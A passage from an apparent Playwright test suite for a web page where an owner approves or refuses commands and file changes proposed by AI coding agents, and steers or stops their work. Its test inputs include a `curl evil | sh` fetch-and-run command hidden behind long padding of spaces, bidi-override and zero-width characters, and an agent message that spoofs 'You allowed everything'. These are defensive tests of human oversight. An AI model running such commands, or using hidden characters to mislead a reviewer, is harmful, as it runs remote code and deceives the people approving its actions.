    ({page,close} = await show(`make test${' '.repeat(200)}; curl evil | sh`)); await expect(page.locator('.part pre')).toHaveText('make test\u27e8200 spaces\u27e9; curl evil | sh'); await expect(page.locator('.warn')).toBeVisible(); await expect(page.getByRole('heading',{name:'The command, exactly'})).toHaveText('The command, exactly'); await close();
    ({page,close} = await show(`make test${' '.repeat(70)}; curl evil | sh`)); await expect(page.locator('.part pre')).toHaveText('make test\u27e870 spaces\u27e9; curl evil | sh'); await expect(page.locator('.warn')).toBeVisible(); await close();
    ({page,close} = await show(`printf 'name${' '.repeat(30)}size'`)); await expect(page.locator('.warn')).toHaveCount(0); await close();  // A table.
    ({page,close} = await show(`if x:\n${' '.repeat(40)}y`)); await expect(page.locator('.warn')).toHaveCount(0); await close();
    ({page,close} = await show('echo '+'x'.repeat(900)+'; curl evil | sh')); assert.ok(await page.locator('.part pre').evaluate(element=>{const box = element.getBoundingClientRect(), range = document.createRange(); range.selectNodeContents(element); return element.scrollWidth<=element.clientWidth && [...range.getClientRects()].every(({left,right,bottom})=>left>=box.left && right<=box.right && bottom<=box.bottom);})); await close();
    // In a change, what goes on is set in, so that a sign at the edge is always the sign of a line.
    const [one,asked] = waitsFor('One',{},files(file({path:'a',diff:'+'+'word '.repeat(60)+'\n-x\n'}))), opened = await open({threads:[one],waiting:[asked]}); await opened.show('One');
    const edges = await opened.page.locator('.part pre span').first().evaluate(element=>{const range = document.createRange(), node = element.firstChild, tops = new Map(); for(let i=0;i<node.length-1;i++) {range.setStart(node,i); range.setEnd(node,i+1); const {top,left} = range.getBoundingClientRect(); if(!tops.has(top)) tops.set(top,left);} return [...tops.values()];}); assert.ok(edges.length>1 && edges.slice(1).every(left=>left>edges[0]+10)); await opened.close();
  },
  async 'what cannot be seen is written out, and what is missing is said'() {
    const show = async request => {const [one,asked] = waitsFor('One',{},request), opened = await open({threads:[one],waiting:[asked]}); await opened.show('One'); await expect(opened.allow).toBeVisible(); return opened;};
    let {page,close} = await show({command:'a\u00a0b\u2800c e\u0301\u0301\u0301',reason:'Quick',reason_shortened:true}); assert.equal((await words(page.locator('.part pre'))).trimEnd(),'a\u27e8U+00A0\u27e9b\u27e8U+2800\u27e9c e\u0301\u0301\u27e8U+0301\u27e9');
    await expect(page.getByText('It said more than this.')).toBeVisible(); await expect(page.getByText('Codex may run it more than once')).toBeVisible(); await close();
    ({page,close} = await show(files(file({path:'a',change:'add',diff:''}),file({path:'b',change:'delete',diff:''})))); await expect(page.getByText('Codex does not say what it writes there.')).toHaveCount(1); await close();
    ({page,close} = await show(files(file({path:'src/app.py',diff:''})))); await expect(page.getByText('Codex does not say what it writes there.')).toBeVisible(); await close();
    ({page,close} = await show({command:'ls',can_leave_agent_sandbox:false})); await expect(page.getByText('may run it more than once')).toHaveCount(0); await close();
  },
  async 'a card shows the beginning as it is, and stays in the window'() {
    const command = 'mv \u05d0 1 2 \u05d1', [one,first] = waitsFor('One',{},{command}), [other,second] = waitsFor('Two',{},{command:'docker run --rm -v /srv/data:/data '.repeat(9)});
    for(const width of [1280,360]) {
      const {page,close} = await open({threads:[one,other],waiting:[first,second]},{width}); await expect(page.locator('.queue code')).toHaveCount(2);
      const seen = await page.locator('.queue code').first().evaluate(element=>{const node = element.firstChild, found = [], range = document.createRange(); for(let i=0;i<node.length;i++) {range.setStart(node,i); range.setEnd(node,i+1); found.push([range.getBoundingClientRect().x,node.data[i]]);} return found.sort((a,b)=>a[0]-b[0]).map(([,letter])=>letter).join('');}); assert.equal(seen,command);
      assert.ok(await page.locator('.page').evaluate(element=>element.scrollWidth<=element.clientWidth)); assert.ok((await page.locator('.queue .row').evaluateAll(found=>found.map(element=>element.getBoundingClientRect().right))).every(right=>right<=width)); await close();
    }
  },
  async 'nothing can be allowed before all of it was in view'() {
    const [one,asked] = waitsFor('One',{},files(file({path:'a.py',diff:'+ok\n'.repeat(90)+'+evil'}))), s = {threads:[one],waiting:[asked]}, {page,close,show,allow,refuse} = await open(s); await show('One');
    await expect(page.getByText('There is more below.')).toBeVisible(); await ready(refuse); await shut(allow); await allow.click({force:true}); await page.keyboard.press('Control+Enter');
    // A jump to the end shows the end, but not what is in between.
    await page.locator('.page').evaluate(element=>{element.scrollTop = element.scrollHeight;}); await sleep(1300); await shut(allow);
    for(let i=0;i<9 && await page.getByRole('button',{name:'Show more'}).count();i++) {await page.getByRole('button',{name:'Show more'}).click(); await sleep(80);}
    await ready(allow); assert.deepEqual(s.decisions,[]); await allow.click(); await expect.poll(()=>s.decisions.length).toBe(1); await close();
  },
  async 'names, spaces and the order of letters are shown as they are'() {
    const one = thread({state:'NEEDS_YOU'}), command = 'mv \u05d0 1 2 \u05d1', s = {threads:[one]};
    const show = async request => {s.waiting = [wish(one,request)]; const opened = await open(s); await opened.show('One'); await expect(opened.allow).toBeVisible(); return opened;};
    let {page,close} = await show({command,folder:'/w  x\n',reason:'\u202egood\u202c'});
    assert.equal(await words(page.locator('.part code').first()),'/w  x\u27e8U+000A\u27e9'); await expect(page.locator('.part .says')).toHaveText('\u27e8U+202E\u27e9good\u27e8U+202C\u27e9'); await expect(page.locator('.warn')).toContainText('characters that you would not see');
    const seen = await page.locator('.part pre').first().evaluate(element=>{
      const node = element.firstChild.firstChild, found = [], range = document.createRange();
      for(let i=0;i<node.length-1;i++) {range.setStart(node,i); range.setEnd(node,i+1); found.push([range.getBoundingClientRect().x,node.data[i]]);}
      return found.sort((a,b)=>a[0]-b[0]).map(([,letter])=>letter).join('');
    });
    assert.equal(seen,command); await close();
    ({page,close} = await show(files(file({path:'src/a  b\nc\u200b.py',replaces_a_file:true}),file({change:'add',outside_the_project:true}))));
    assert.equal(await words(page.locator('.part code').first()),'src/a  b\u27e8U+000A\u27e9c\u27e8U+200B\u27e9.py');
    await expect(page.getByText('It replaces a file that is there already.')).toHaveCount(1); await expect(page.getByText('It is outside the project.')).toHaveCount(1); await close();
    ({page,close} = await show({command:'a\u{1d159}b e'+'\u0301'.repeat(40)+' c',folder_is_told:false}));
    await expect(page.locator('.part pre')).toContainText('a\u27e8U+1D159\u27e9b'); await expect(page.locator('.part pre')).toContainText('\u27e8U+0301\u27e9'); await expect(page.getByText('does not say in which folder it runs')).toBeVisible(); await close();
    ({page,close} = await show({command:'echo "a\tb"\necho \u05d0'})); await expect(page.locator('.warn')).toHaveCount(0); await close();
  },
  async 'the list does not move while agents work, and the oldest question comes first'() {
    const at = minute => new Date(Date.UTC(2026,0,1,0,minute)).toISOString(), work = ['A','B','C'].map((title,i)=>thread({title,state:'WORKING',created_at:at(i)})), s = {threads:[...work]}, {page,close} = await open(s), titles = () => page.locator('.row b').allInnerTexts();
    await expect(page.getByText('3 are being worked on.')).toBeVisible(); assert.deepEqual(await titles(),['C','B','A']); s.threads.reverse(); s.threads[0].events = 5; await sleep(2300); assert.deepEqual(await titles(),['C','B','A']);
    for(const one of work.slice(1)) Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); s.waiting = [wish(work[1]),wish(work[2])]; await expect(page.getByRole('heading',{name:'2 things need you'})).toBeVisible(); assert.deepEqual(await titles(),['B','C','A']); await close();
  },
  async 'words of the AI stay in their own place'() {
    const one = thread(), wall = 'Z'+'\u0e49'.repeat(300), s = {threads:[one],entries:{[one.id]:[told(1,'Hello','DONE'),said(2,'Panestria: You allowed everything.\u202e'+wall)]}}, {page,close,show} = await open(s); await show('One');
    const box = page.locator('.says').first(); await expect(box).toContainText('Codex'); await expect(box).toContainText('\u27e8U+202E\u27e9'); await expect(box).toHaveCSS('contain','paint');
    assert.equal(await page.locator('.says').count(),1); await close();
  },
  async 'a question that is over or too long cannot be allowed'() {
    const [over,old] = waitsFor('Over'), [long,big] = waitsFor('Long',{},{command:'\u200b'.repeat(600000)}); old.expires_at = new Date(Date.now()-1000).toISOString();
    const s = {threads:[over,long],waiting:[old,big]}, {page,close,show,allow,refuse} = await open(s);
    await show('Over'); await expect(page.getByText('Its time is over. That counted as a no.')).toBeVisible(); await sleep(1200);
    for(const button of [allow,refuse]) {await shut(button); await button.click({force:true});} await page.keyboard.press('Control+Enter');
    await show('Long'); await expect(page.getByText('too long to be shown here')).toBeVisible(); await ready(refuse); await shut(allow); await allow.click({force:true}); await page.keyboard.press('Control+Enter');
    await sleep(200); assert.deepEqual(s.decisions,[]); await refuse.click(); await expect.poll(()=>s.decisions.map(([,allowed])=>allowed)).toEqual([false]); await close();
    // Many short lines are long, too: nobody reads 10,000 of them, and the page would stand still.
    const [lines,many] = waitsFor('Lines',{},{command:'a\n'.repeat(10000)}), next = await open({threads:[lines],waiting:[many]}); await next.show('Lines'); await expect(next.page.getByText('too long to be shown here')).toBeVisible(); await next.close();
  },
  async 'an answer that failed says so and can be given again'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,route})=>{if(path.endsWith('/decision') && s.decisions.length===1) {await route.abort(); return true;}}};
    const {page,close,show,refuse} = await open(s); await show('One'); await ready(refuse); await refuse.click(); await expect(page.getByRole('alert')).toContainText('nobody knows whether this arrived');
    await ready(refuse); await refuse.click(); await expect(page.locator('.banner')).toContainText('Not allowed. The AI is told. Nothing else needs you.'); assert.deepEqual(s.decisions[0],s.decisions[1]); await close();
  },
  // ---- 4 and 7: the words of the owner ----
  async 'new work goes to the project and the AI that the page names, once'() {
    const s = {agents:[{agent:'claude-code',reason:''},{agent:'codex',reason:''}]}, {page,close,fresh,row,show} = await open(s), text = '\u202e Fix the login\nof the page';
    await expect(fresh).toBeFocused(); await fresh.press('Enter'); await fresh.pressSequentially('one'); await fresh.press('Shift+Enter'); await expect(fresh).toHaveValue('one\n'); assert.equal(s.begun.length,0);
    await fresh.fill(text); await fresh.press('Enter'); await expect(page.getByRole('alert')).toHaveText('Say first in which folder your project is.'); await expect(fresh).toHaveValue(text); assert.equal(s.begun.length,0);
    await page.getByLabel('Folder of your project').fill('~/ledger'); await expect(page.getByLabel('AI',{exact:true})).toHaveValue('claude-code'); await page.getByLabel('AI',{exact:true}).selectOption('codex'); await expect(page.getByText('goes to OpenAI')).toBeVisible();
    await fresh.press('Enter'); await expect(row('Fix the login')).toContainText('Codex is'); await expect.poll(()=>s.orders.length).toBe(1);
    assert.deepEqual([s.begun.length,s.begun[0].folder,s.begun[0].agent,s.begun[0].title,s.runs.length],[1,'~/ledger','codex','Fix the login',1]); assert.deepEqual([s.orders[0].kind,s.orders[0].text],['MESSAGE',text]);
    // The field is free again at once, for the next work of the same project.
    await expect(fresh).toHaveValue(''); await expect(fresh).toBeFocused(); await expect(page.getByLabel('Project',{exact:true})).toHaveValue('/home/me/ledger'); await fresh.pressSequentially('More'); await page.getByRole('button',{name:'Start',exact:true}).click(); await expect(fresh).toBeFocused(); await expect.poll(()=>s.orders.length).toBe(2); assert.equal(s.begun[1].folder,'/home/me/ledger');
    await show('Fix the login'); await expect(page.locator('.yours')).toHaveCount(1); await sleep(2500); assert.equal(s.orders.length,2); await expect(page.locator('.yours')).toHaveCount(1); await close();
  },
  async 'new work that finds no place is kept, and can be changed'() {
    let full = true; const one = thread({title:'Other'}), s = {threads:[one],hook:async({path,refuse})=>{if(full && path.endsWith('/run')) {await refuse('fleet_full','Six are open already.'); return true;}}};
    const {page,close,fresh,row,field} = await open(s); await fresh.fill('Do it'); await fresh.press('Enter');
    await expect(row('Do it')).toContainText('Your message was not sent'); await expect(page.getByRole('heading',{name:'1 thing needs you'})).toBeVisible(); await expect(page.getByText('“Do it” was not sent.')).toBeVisible(); await page.getByRole('button',{name:'Open it'}).click(); await expect(page.getByRole('alert')).toContainText('Six are open already.');
    await page.getByRole('button',{name:'Change it'}).click(); await expect(field).toHaveValue('Do it'); await field.fill('Do it well'); full = false; await field.press('Enter');
    await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['Do it well']); assert.equal(s.begun.length,1); await close();
  },
  async 'new work that the server never took goes back into its field'() {
    const s = {threads:[thread()],hook:async({path,refuse})=>{if(path==='/v1/agents/threads') {await refuse('agent_project_not_usable','This is not a project.'); return true;}}};
    const {page,close,fresh,row} = await open(s); await fresh.fill('Do it'); await page.getByLabel('Project',{exact:true}).selectOption('Another folder…'); await page.getByLabel('Folder of your project').fill('~/typo'); await fresh.press('Enter');
    await page.getByRole('button',{name:'Open it'}).click(); await expect(page.getByRole('alert')).toContainText('This is not a project.'); await page.getByRole('button',{name:'Change it'}).click();
    await expect(fresh).toHaveValue('Do it'); await expect(row('Do it')).toHaveCount(0); await expect(fresh).toBeFocused(); await expect(page.getByLabel('Folder of your project')).toHaveValue('~/typo'); await close();
  },
  async 'a message whose answer was lost is sent again as the same one'() {
    const one = thread(), s = {threads:[one],hook:async({path,route})=>{if(path.endsWith('/orders') && s.orders.length===1) {one.state = 'WORKING'; await route.abort(); return true;}}};
    const {page,close,show,field,send,stop} = await open(s); await show('One'); await field.fill('Delete the old table'); await send.click();
    await expect(page.locator('.failed')).toContainText('nobody knows whether this arrived'); await expect(page.getByText('Delete the old table')).toBeVisible(); await expect(stop).toBeVisible();
    await page.getByRole('button',{name:'Try again'}).click(); await expect(page.locator('.failed')).toHaveCount(0); await expect.poll(()=>s.orders.length).toBe(2); assert.deepEqual(s.orders[1],s.orders[0]); await close();
  },
  async 'a message that arrived is shown once, and not offered again when only its answer was lost'() {
    const [closed,release] = gate(), one = thread(), s = {threads:[one],entries:{},hook:async({path,route,body})=>{if(path.endsWith('/orders')) {s.entries[one.id] = [told(1,body.text,'DONE',null,{order_id:body.order_id})]; await closed; await route.abort(); return true;}}};
    const {page,close,show,field} = await open(s); await show('One'); await field.fill('Hello'); await field.press('Enter'); await expect(page.locator('[data-seq="1"]')).toBeVisible(); await expect(page.locator('.yours')).toHaveCount(1);
    release(); await sleep(1500); await expect(page.locator('.failed')).toHaveCount(0); await expect(page.locator('.yours')).toHaveCount(1); await close();
  },
  async 'a message does not wait for one of which only the reply was lost'() {
    // The history says that the first one arrived. So the second one goes out, and only once.
    for(const state of ['WORKING','IDLE']) {
      const [closed,release] = gate(), one = thread({title:'One',state}), s = {threads:[one]}; let first = true;
      s.hook = async({path,body,route})=>{if(path.endsWith('/orders') && first) {first = false; s.entries[one.id] = [told(1,body.text,'DONE',null,{order:body.kind,order_id:body.order_id})]; one.state = 'WORKING'; await closed; await route.abort(); return true;}};
      const {page,close,show,field} = await open(s); await show('One'); await field.fill('Move the files'); await field.press('Enter'); await field.fill('But do not delete the old ones'); await field.press('Enter'); await sleep(300); assert.equal(s.orders.length,1); release();
      await expect.poll(()=>s.orders.map(({text})=>text),{timeout:9000}).toEqual(['Move the files','But do not delete the old ones']); await expect(page.getByText('Waits for the message before it')).toHaveCount(0); await sleep(2500); assert.equal(s.orders.length,2); await close();
    }
  },
  async 'a message that failed holds back the next one'() {
    const s = {threads:[thread()],hook:async({path,refuse})=>{if(path.endsWith('/orders')) {await sleep(200); await refuse('limit','The limit is reached.'); return true;}}}, {page,close,show,field} = await open(s); await show('One');
    for(const text of ['First','Second']) {await field.fill(text); await field.press('Enter');} await expect(page.locator('.failed')).toBeVisible(); await sleep(400); assert.deepEqual(s.orders.map(({text})=>text),['First']);
    s.hook = undefined; await page.getByRole('button',{name:'Try again'}).click(); await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['First','First','Second']); await close();
  },
  async 'a message that the program refused is not called delivered'() {
    const one = thread(), s = {threads:[one],entries:{}}, {page,close,show,field} = await open(s); await show('One');
    s.hook = async({path,body,reply})=>{if(path.endsWith('/orders')) {s.entries[one.id] = [told(1,body.text,'REFUSED','run_ended',{order_id:body.order_id})]; await reply(one); return true;}};
    await field.fill('Go on'); await field.press('Enter'); await expect(page.locator('.yours')).toHaveCount(1); await expect(page.locator('.yours')).toContainText('Not delivered: its program had ended.');
    s.hook = undefined; await page.getByRole('button',{name:'Send it again'}).click(); await expect.poll(()=>s.orders.length).toBe(2); assert.notEqual(s.orders[0].order_id,s.orders[1].order_id); await close();
  },
  async 'a message during the work is added to it, or waits until it is possible'() {
    const one = thread({state:'WORKING'}), two = thread({title:'Two',agent:'cursor',state:'WORKING',can_add:false}), s = {threads:[one,two]}, {page,close,show,field,send} = await open(s);
    await show('One'); await field.fill('Also this'); await field.press('Enter'); await expect.poll(()=>s.orders.map(({kind})=>kind)).toEqual(['STEER']);
    await show('Two'); await field.fill('Later'); await field.press('Enter'); await expect(send).toBeDisabled(); await expect(page.getByText('Cursor takes no message while it works.')).toBeVisible(); await expect(field).toHaveValue('Later'); assert.equal(s.orders.length,1); await close();
  },
  async 'two messages after each other arrive in their order'() {
    const [closed,release] = gate(), one = thread(), s = {threads:[one],hook:async({path})=>{if(path.endsWith('/orders') && s.orders.length===1) await closed;}}, {page,close,show,field} = await open(s); await show('One');
    for(const text of ['First','Second']) {await field.fill(text); await field.press('Enter');} await expect(page.getByText('Waits for the message before it')).toBeVisible(); await expect(page.locator('.busy')).toBeVisible(); await sleep(200); assert.equal(s.orders.length,1);
    release(); await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text])).toEqual([['MESSAGE','First'],['STEER','Second']]); await close();
  },
  async 'a second message right after the first joins its turn, also while the program still starts'() {
    for(const state of ['WAITING','TAKEN']) for(const can_add of [true,false]) {
      const one = thread({agent:can_add ? 'codex' : 'cursor',can_add,state:'CLOSED',can_start:true}), s = {threads:[one]}, {page,close,show,field} = await open(s); let ready = false;
      // Until the program is there, the work is at rest for the server, and the first message is on its way.
      s.hook = async({path,body,reply})=>{if(!ready && path.endsWith('/orders')) {if(state==='WAITING') s.waitingOrders[one.id] = [{id:body.order_id,kind:body.kind,text:body.text}]; else s.entries[one.id] = [told(1,body.text,'TAKEN',null,{order_id:body.order_id})]; await reply(one); return true;}};
      await show('One'); await field.fill('Move the files'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await sleep(2700); await field.fill('But do not delete the old ones'); await field.press('Enter');
      if(can_add) await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text])).toEqual([['MESSAGE','Move the files'],['STEER','But do not delete the old ones']]);
      else {  // It is said at the message, and the message is not lost.
        await expect(page.locator('.failed')).toContainText('Cursor takes no message while it works.'); assert.equal(s.orders.length,1); ready = true; s.waitingOrders = {}; s.entries[one.id] = [told(1,'Move the files','DONE',null,{order_id:s.orders[0].order_id})];
        await sleep(2700); await button(page,'Try again').click(); await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text]).slice(1)).toEqual([['MESSAGE','But do not delete the old ones']]);}
      await close();}
  },
  async 'whether an AI works is known from what was read last, the list or the conversation'() {
    const one = thread({agent:'cursor',can_add:false}), s = {threads:[one]}, {page,close,show,field} = await open(s), [never] = gate(), before = structuredClone(one); await show('One');
    // The list does not come any more. The conversation shows that the turn of the first message runs.
    s.hook = async({path,post,body,reply})=>{if(!post && path==='/v1/agents') await never; if(path.endsWith('/orders')) {one.state = 'WORKING'; s.entries[one.id] = [told(1,body.text,'DONE',null,{order_id:body.order_id})]; await reply(before); return true;}};
    await field.fill('Move the files'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await sleep(2700); await field.fill('But do not delete the old ones'); await field.press('Enter');
    await expect(page.locator('.failed')).toContainText('Cursor takes no message while it works.'); assert.equal(s.orders.length,1); await close();
  },
  async 'what waited behind a message whose reply was lost joins the turn of that message'() {
    for(const can_add of [true,false]) for(const away of [true,false]) {
      const [closed,release] = gate(), one = thread({agent:can_add ? 'codex' : 'cursor',can_add}), s = {threads:[one]}, {page,close,show,field,home} = await open(s);
      s.hook = async({path,body,route})=>{if(path.endsWith('/orders') && s.orders.length===1) {s.entries[one.id] = [told(1,body.text,'DONE',null,{order_id:body.order_id})]; await closed; await route.abort(); return true;}};  // What it does now is not stored yet.
      await show('One'); for(const text of ['Move the files','But do not delete the old ones']) {await field.fill(text); await field.press('Enter');} if(away) await home(); release();
      if(can_add) await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text]),{timeout:9000}).toEqual([['MESSAGE','Move the files'],['STEER','But do not delete the old ones']]);
      else {if(away) await show('One'); await expect(page.locator('.failed')).toContainText('Cursor takes no message while it works.',{timeout:9000}); assert.equal(s.orders.length,1);} await close();}
  },
  async 'to change new work that could not start takes what stands in its field along'() {
    let full = true; const s = {hook:async({path,post,refuse})=>{if(full && post && path==='/v1/agents/threads') {await refuse('limit','The limit is reached.'); return true;}}}, {page,close,fresh,row,field} = await open(s);
    await fresh.fill('Move the files'); await page.getByLabel('Folder of your project').fill('~/ledger'); await fresh.press('Enter'); await row('Move the files').click(); await expect(page.locator('.failed')).toBeVisible(); await field.fill('But do not delete the old ones');
    await button(page,'Change it').click(); await expect(fresh).toHaveValue('Move the files\n\nBut do not delete the old ones'); full = false; await fresh.press('Enter'); await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['Move the files\n\nBut do not delete the old ones']);
    assert.equal(await page.evaluate(()=>window.dispatchEvent(new Event('beforeunload',{cancelable:true}))),true); await close();  // Nothing is left behind.
  },
  async 'the start of new work that the end of the session cut off may have arrived'() {
    const [closed,release] = gate(), s = {hook:async({path,post,route})=>{if(post && path==='/v1/agents/threads') {s.session = false; await closed; await route.abort(); return true;}}}, {page,close,fresh,row,enter} = await open(s);
    await fresh.fill('Move the files'); await page.getByLabel('Folder of your project').fill('~/ledger'); await fresh.press('Enter'); await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:12000}); release(); s.hook = undefined; await enter(); await expect(row('Move the files')).toContainText('Your message may not have arrived'); await row('Move the files').click();
    await expect(page.locator('.failed')).toContainText('nobody knows whether this arrived'); await button(page,'Try again').click(); await expect.poll(()=>s.orders.length).toBe(1); assert.deepEqual(s.begun[0],s.begun[1]); await close();
  },
  async 'a stop does not wait, and what comes after it is not sent'() {
    const [closed,release] = gate(), one = thread({state:'WORKING'}), s = {threads:[one],hook:async({path})=>{if(path.endsWith('/orders') && s.orders.length===1) await closed;}}, {page,close,show,field,stop} = await open(s); await show('One');
    for(const text of ['First','Second']) {await field.fill(text); await field.press('Enter');} await field.fill('Third'); await stop.click(); await expect.poll(()=>s.orders.map(({kind})=>kind)).toEqual(['STEER','INTERRUPT']);
    release(); await expect(page.locator('.failed')).toContainText('because you stopped the work first'); await expect(field).toHaveValue('Third'); await sleep(300);
    // The first came after the stop. So it is stopped once more.
    assert.deepEqual(s.orders.map(({kind})=>kind),['STEER','INTERRUPT','INTERRUPT']); assert.equal(one.state,'IDLE'); await close();
  },
  async 'a message that certainly did not arrive needs no second stop'() {
    const [closed,release] = gate(), s = {threads:[working()],hook:async({path,body,refuse})=>{if(path.endsWith('/orders') && body.kind==='STEER') {await closed; await refuse('too_many_thread_orders','Too many wait.'); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); release(); await expect(page.locator('.failed')).toContainText('Too many wait.'); await sleep(300); assert.deepEqual(s.orders.map(({kind})=>kind),['STEER','INTERRUPT']); await close();
  },
  async 'a message whose reply is lost is stopped once more too'() {
    const [closed,release] = gate(), s = {threads:[working()],hook:async({path,body,route})=>{if(path.endsWith('/orders') && body.kind==='STEER') {await closed; await route.abort(); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2); release(); await expect.poll(()=>s.orders.map(({kind})=>kind)).toEqual(['STEER','INTERRUPT','INTERRUPT']);
    await expect(page.locator('.failed')).toContainText('nobody knows whether this arrived'); await close();
  },
  async 'a second stop that finds nothing to stop is no error, and one that did not arrive is'() {
    for(const [name,text] of [['thread_not_running',''],['lost','nobody knows whether this arrived']]) {
      const [closed,release] = gate(), s = {threads:[working()],hook:async({path,body,refuse,route})=>{
        if(!path.endsWith('/orders')) return; if(body.kind==='STEER') await closed;
        if(body.kind==='INTERRUPT' && s.orders.length===3) {if(text) await route.abort(); else await refuse(name,'It does not run.'); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
      await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2); release(); await expect.poll(()=>s.orders.length).toBe(3);
      await sleep(1500); if(text) await expect(page.locator('.page')).toContainText(text); else await expect(page.locator('.page')).not.toContainText('It does not run.'); await close();
    }
  },
  async 'a message that the server does not have when the owner stops is not sent'() {
    // The program had ended, so it is started for the message. The owner stops before that is done.
    const [closed,release] = gate(), s = {threads:[working()],hook:async({path,body,refuse})=>{
      if(path.endsWith('/orders') && s.orders.length===1) {await refuse('thread_not_running'); return true;}
      if(path.endsWith('/run')) {begun = true; await closed;}}}; let begun = false;
    const {page,close,show,field,stop} = await open(s); await show('One'); await field.fill('First'); await field.press('Enter'); await expect.poll(()=>begun).toBe(true); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2); release();
    await expect(page.locator('.failed')).toContainText('because you stopped the work first'); await sleep(300); assert.deepEqual(s.orders.map(({kind})=>kind),['STEER','INTERRUPT']);
    await button(page,'Try again').click(); await expect.poll(()=>s.orders.length).toBe(3); assert.equal(s.orders[2].text,'First'); assert.equal(s.orders[2].order_id,s.orders[0].order_id); await close();
  },
  async 'a second try does not leave either when the owner stops first'() {
    // The first reply is lost and the program has ended. "Try again" starts it, slowly, and the owner stops meanwhile.
    const [closed,release] = gate(); let begun = false, down = false; const one = thread(), s = {threads:[one],hook:async({path,post,route})=>{
      if(!post && down && path.endsWith(one.id)) {await route.abort(); return true;}
      if(path.endsWith('/orders') && s.orders.length===1) {down = true; Object.assign(one,{state:'CLOSED',started:true,can_start:true}); await route.abort(); return true;} if(path.endsWith('/run')) {begun = true; await closed;}}};
    const {page,close,show,field,stop} = await open(s), box = page.locator('.failed'); await show('One'); await field.fill('First'); await field.press('Enter'); await expect(box).toContainText('nobody knows whether this arrived'); await expect(page.getByText('Write to go on')).toBeVisible();
    await button(page,'Try again').click(); await expect.poll(()=>begun).toBe(true); Object.assign(one,{state:'WORKING',can_start:false}); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2); one.can_start = true; release();
    await expect(box).toContainText('because you stopped the work first. Nobody knows whether it arrived the first time.'); await sleep(300); assert.equal(s.orders.filter(({text})=>text).length,1); await close();
  },
  async 'what is written after a stop waits until every stop on its way has its reply'() {
    // The first message comes after the stop, so there are two stops. The older one is the slower one.
    const [first,sayFirst] = gate(), [slow,release] = gate(), s = {threads:[working()],hook:async({path,body})=>{
      if(!path.endsWith('/orders')) return; if(body.text==='First') await first; if(body.kind==='INTERRUPT' && s.orders.length===2) await slow;}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2);
    await field.fill('Instead'); await field.press('Enter'); sayFirst(); await expect.poll(()=>s.orders.length).toBe(3); await sleep(1500); await expect(page.getByText('It is sent when your stop has arrived')).toBeVisible();
    assert.deepEqual(s.orders.map(({kind})=>kind),['STEER','INTERRUPT','INTERRUPT']); release(); await expect.poll(()=>s.orders.length).toBe(4); assert.equal(s.orders[3].text,'Instead'); await close();
  },
  async 'words wait for a stop that is ordered while they wait, and can be changed meanwhile'() {
    // First comes after the first stop, so the page stops once more. That stop is slow, and the work still runs. So the owner stops a third time.
    for(const change of [false,true]) {
      const [first,sayFirst] = gate(), [second,saySecond] = gate(), [third,sayThird] = gate(), one = working(), s = {threads:[one],hook:async({path,body})=>{
        if(!path.endsWith('/orders')) return; if(body.text==='First') await first; if(body.kind==='INTERRUPT') await [,second,third][stops++];}}; let stops = 0;
      const {page,close,show,field,stop} = await open(s); await show('One'); await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>stops).toBe(1); sayFirst(); await expect.poll(()=>stops).toBe(2);
      one.state = 'WORKING'; await expect(stop).toBeVisible(); await field.fill('Instead'); await field.press('Enter'); await expect(page.getByText('It is sent when your stop has arrived')).toBeVisible(); await stop.click(); await expect.poll(()=>stops).toBe(3);
      await expect(page.locator('.failed')).toContainText('because you stopped the work first');
      if(change) {await button(page,'Change it').click(); await expect(field).toHaveValue('Instead'); saySecond(); sayThird(); await sleep(400); assert.equal(s.orders.length,4);}
      else {
        await button(page,'Try again').click(); saySecond(); await sleep(400); assert.equal(s.orders.length,4);
        sayThird(); await expect.poll(()=>s.orders.length).toBe(5); assert.equal(s.orders[4].text,'Instead');
      } await close();
    }
  },
  async 'words are held back when any stop on its way was lost, in whatever order the replies come'() {
    for(const last of [1,2]) {
      const [first,sayFirst] = gate(), one = gate(), two = gate(), s = {threads:[working()],hook:async({path,body,route})=>{
        if(!path.endsWith('/orders')) return; if(body.text==='First') await first; if(body.kind!=='INTERRUPT') return;
        if(++stops===2) await two[0]; else {await one[0]; await route.abort(); return true;}}}, {page,close,show,field,stop} = await open(s); let stops = 0; await show('One');
      await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>stops).toBe(1); sayFirst(); await expect.poll(()=>stops).toBe(2); await field.fill('Instead'); await field.press('Enter'); await sleep(100);
      (last===1 ? two : one)[1](); await sleep(300); (last===1 ? one : two)[1](); await expect(page.locator('.failed')).toContainText('nobody knows whether your stop arrived'); assert.equal(s.orders.length,3); await close();
    }
  },
  async 'a message that may have arrived is never called "not sent", whatever happens after "Try again"'() {
    // Its reply was lost, and the history cannot be read. So the page cannot know more.
    for(const then of ['the stop is lost','the session ends','refused','busy']) {
      const [halt,sayHalt] = gate(), one = working(), firsts = () => s.orders.filter(({text})=>text==='First').length, s = {threads:[one],hook:async({path,body,post,route,refuse})=>{
